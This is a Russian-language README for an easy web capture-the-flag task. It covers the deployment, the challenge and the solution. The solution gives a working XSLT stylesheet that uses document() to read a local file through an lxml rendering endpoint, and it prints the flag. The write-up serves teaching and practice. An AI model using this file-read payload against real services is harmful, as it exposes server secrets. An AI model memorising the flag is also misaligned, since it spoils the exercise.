# Теле‑перфоратор | Easy | Web

## Информация

> На нашей интерактивной карте фронта вы увидите города-рубежи и линию наступления. Ваши решения — это приказы в «телеперфоратор», который визуализирует план операции.
>
> **Адрес:** `http://<ip>:3355`

## Деплой

```sh
cd deploy
docker-compose up --build -d
```

## Выдать участникам

IP:PORT сервера.

## Описание

Участникам доступен «телеперфоратор» — сервис визуализации оперативных сводок. Он принимает на вход XML-план и XSL-тему, на выходе — красивую HTML/SVG‑карту операции. Внутри — ошибочная политика доступа XSLT: **запрещена сеть, но разрешён локальный файловый ввод**. Через XSL можно подтянуть локальные документы на сервере.

Суть: обойти «мирную» визуализацию, заставив шаблон считать секретный документ штаба и извлечь флаг.

## Решение

Есть endpoint `/render` (POST), принимающий файлы `plan` (XML) и `skin` (XSL). Сервер применяет XSL к XML с использованием `lxml.etree.XSLT` и `XSLTAccessControl(read_file=True, read_network=False, ...)`.

В XSLT 1.0 для LFI подходит функция `document()` — она читает **локальные XML‑файлы**. Флаг хранится в `/app/secret/flag.xml`. Достаточно шаблона:

```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text" omit-xml-declaration="yes"/>
  <xsl:template match="/">
    <xsl:value-of select="document('file:///app/secret/flag.xml')/flag"/>
  </xsl:template>
</xsl:stylesheet>
```

Отправляем его как `skin`, любой валидный XML — как `plan`. Чтобы сервер вернул чистый текст, используем `?raw=1`.

См. [solve/solve.py](solve/solve.py).

## Флаг

`GOCTF{FRONT_OPERATIONS_XSLT_DOC}`
